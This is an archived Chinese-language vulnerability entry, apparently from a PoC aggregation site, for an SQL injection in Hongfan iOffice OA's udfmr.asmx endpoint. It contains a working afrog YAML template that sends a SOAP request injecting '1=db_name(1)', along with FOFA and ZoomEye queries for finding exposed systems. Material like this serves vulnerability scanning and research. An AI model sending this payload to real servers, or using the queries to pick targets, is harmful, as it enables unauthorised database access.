---
title: 'ioffice-oa-udfmr-asmx-sql-inject: 红帆OA udfmr.asmx SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 红帆
product: 红帆OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ioffice-oa-udfmr-asmx-sql-inject.yaml
biupoc_url: https://poc.biu.life/ti/QvIvoFIot69UerZSh7luVGOxDp5ePFfBkgJDV-ttbSNXXCfbINp3Ow1QXh7iX6BpEbEKxzc_uMD8BN8ZZ_r-40N06UfR2QpDglRorYX2rXJ0LFYMWUyIjX0
references:
- https://github.com/Sweelg/iOffice-udfmr-sqlvuln
- https://zone.ci/aliyun/ali_highrisk/306019.html
- https://cn-sec.com/archives/1666071.html
- https://www.ddpoc.com/DVB-2022-3806.html
- https://avd.aliyun.com/detail?id=AVD-2022-1399793
- https://github.com/D2550/ioffice_exp
- https://cn-sec.com/archives/2545206.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hongfan-ioffice-sqli.yaml
---

# ioffice-oa-udfmr-asmx-sql-inject: 红帆OA udfmr.asmx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QvIvoFIot69UerZSh7luVGOxDp5ePFfBkgJDV-ttbSNXXCfbINp3Ow1QXh7iX6BpEbEKxzc_uMD8BN8ZZ_r-40N06UfR2QpDglRorYX2rXJ0LFYMWUyIjX0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：红帆OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

红帆iOffice.net udfmr.asmx处存在SQL注入漏洞，攻击者可以从其中获取数据库权限。fofa: app="红帆-ioffice"zoomeye: app:"红帆 ioffice"

## PoC

```yaml
id: ioffice-oa-udfmr-asmx-sql-inject

info:
  name: 红帆OA udfmr.asmx SQL注入漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    红帆iOffice.net udfmr.asmx处存在SQL注入漏洞，攻击者可以从其中获取数据库权限。
    fofa: app="红帆-ioffice"
    zoomeye: app:"红帆 ioffice"
  tags: ioffice,hongfan,sqlinject
  created: 2023/10/27

rules:
  r0:
    request:
      method: POST
      path: /iOffice/prg/set/wss/udfmr.asmx
      headers:
        SOAPAction: "http://tempuri.org/ioffice/udfmr/GetEmpSearch"
        Content-Type: text/xml; charset=utf-8
      body: |
        <?xml version="1.0" encoding="utf-8"?>
        <soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
          <soap:Body>
            <GetEmpSearch xmlns="http://tempuri.org/ioffice/udfmr">
              <condition>1=db_name(1)</condition>
            </GetEmpSearch>
          </soap:Body>
        </soap:Envelope>
    expression: response.status == 500 && response.body.bcontains(b"'master'") && response.headers["content-type"].contains("text/xml") && response.body.bcontains(b'System.Data.SqlClient.SqlException:')
expression: r0()
```

独立文件：[`pocs/2025/2025_ioffice-oa-udfmr-asmx-sql-inject-红帆oa-udfmr-asmx-sql注入漏洞.yaml`](../../pocs/2025/2025_ioffice-oa-udfmr-asmx-sql-inject-红帆oa-udfmr-asmx-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ioffice-oa-udfmr-asmx-sql-inject.yaml
- https://github.com/Sweelg/iOffice-udfmr-sqlvuln
- https://zone.ci/aliyun/ali_highrisk/306019.html
- https://cn-sec.com/archives/1666071.html
- https://www.ddpoc.com/DVB-2022-3806.html
- https://avd.aliyun.com/detail?id=AVD-2022-1399793
- https://github.com/D2550/ioffice_exp
- https://cn-sec.com/archives/2545206.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hongfan-ioffice-sqli.yaml
